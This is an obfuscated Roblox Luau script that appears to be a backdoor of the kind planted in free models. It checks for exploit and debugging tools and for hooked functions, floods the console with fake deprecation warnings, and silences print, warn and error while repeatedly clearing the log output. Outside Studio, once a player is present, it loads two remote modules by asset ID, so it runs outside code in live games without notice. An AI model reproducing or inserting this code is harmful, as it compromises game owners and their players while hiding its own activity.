
local v1 = nil

if getgc then
    kjPKkuCSyOzB()

    return
elseif debug.getconstants then
    kjPKkuCSyOzB()

    return
elseif islclosure then
    kjPKkuCSyOzB()
else
    local _O = v1('\2?\u{fffd}O', 1, 7, '\u{fffd}\u{793}U\u{fffd}\16\u{fffd}\u{fffd}N', 22)
    local __2u = v1('\u{fffd}\0172u', 2, 5, "\u{fffd}6U\f'FW", 42)
    local v4 = v1('\5\u{fffd}\u{fffd}\u{fffd}', 3, 4, '\20\u{fffd}\u{fffd}\u{fffd}G', 18)
    local u5 = getfenv
    local u6 = {
        v1('\u{fffd}\u{fffd}\1\u{fffd}', 4, 7, '\u{fffd}k\u{fffd}\u{fffd}n\u{fffd}\20{e\u{fffd}-K', 47),
        v1('M\u{fffd}\u{fffd}K', 5, 8, "@\23\u{fffd}!\u{fffd}~z\25'", 28),
        (v1('.\u{fffd}*q', 6, 4, '\u{fffd}\u{f9}:\u{26c}\u{fffd}\u{fffd}\u{fffd}(O', 23)),
    }
    local u7 = {
        (v1('\14\r@[', 7, 8, "\6'\u{fffd}\r\u{fffd}2$\u{fffd}\u{fffd}i\5\u{fffd}\u{fffd}\2c\u{fffd}\u{fffd}\u{fffd}\6", 32)),
    }
    local u8 = u5()[__2u][v4]
    local u9 = 0

    local function u10()
        kjPKkuCSyOzB()
    end

    pcall(function()
        local v11, v12, v13 = pairs(u7)

        while true do
            local u14

            v13, u14 = v11(v12, v13)

            if v13 == nil then
                break
            end

            table.foreach(u6, function(_, p15)
                if u5()[p15] == u5()[u14] then
                    u10()
                end
            end)

            local v16, v17, v18, v19 = u8(u5()[u14], 'als')

            if v16 ~= 0 or v17 == false then
                u10()
            end
            if v18 >= 0 then
                u10()
            end
            if v19 ~= _O then
                u10()
            end

            local u20 = false
            local v21 = {
                __tostring = function()
                    u20 = true

                    return 589181337
                end,
            }
            local u22 = setmetatable({}, v21)

            pcall(function()
                u5()[u14](u22)
            end)

            if u20 then
                u10()
            end

            table.foreach(u6, function(_, p23)
                local u24 = u5()[p23]
                local u25 = false

                u5()[p23] = function(...)
                    u25 = true

                    return u24(...)
                end

                if u25 then
                    u10()
                end

                u5()[p23] = u24
            end)

            u9 = u9 + 1
        end
    end)

    if u9 == #u7 then
        for _ = 0, 5000 do
            warn('CreateCollision Group is deprecated, please use RegisterCollisionGroup instead.')
        end
        for _ = 0, 10 do
            task.spawn(pcall, require, math.random(10000000, 999999999) * 1030)
        end

        local _LogService = game:GetService('LogService')
        local _RunService = game:GetService('RunService')
        local _Players = game:GetService('Players')

        game:GetService('ReplicatedStorage')

        local function u29()
            function print() end
            function warn() end
            function error() end

            pcall(function()
                _LogService:ClearOutput()
            end)
        end
        local function u33()
            local v30 = {}

            for v31 = 1, 10 do
                v30[v31] = math.random(1000, 9999)
            end

            task.wait(0.1)

            for v32 = 1, 10 do
                if not v30[v32] then
                    u29()
                end
            end
        end
        local function u34()
            function print() end
            function warn() end
            function error() end
            function info() end
            function debug() end

            pcall(function()
                _LogService.MessageOut:Connect(function()
                    _LogService:ClearOutput()
                end)
            end)
            task.spawn(function()
                while true do
                    task.wait(0.5)
                    pcall(function()
                        _LogService:ClearOutput()
                    end)
                end
            end)
            task.spawn(function()
                while true do
                    task.wait(1)
                    pcall(function()
                        for _ = 1, 50 do
                            _LogService:ClearOutput()
                        end
                    end)
                end
            end)
        end

        task.spawn(function()
            u34()
            u29()
            u33()
            task.spawn(function()
                while true do
                    task.wait(2)
                    u29()
                    u33()
                end
            end)

            if not _RunService:IsStudio() then
                repeat
                    task.wait(2)
                until #_Players:GetPlayers() >= 1

                task.spawn(function()
                    task.spawn(require, 70780776052919)
                    task.spawn(require, 136421125273447)
                end)
            end
        end)
    end
end
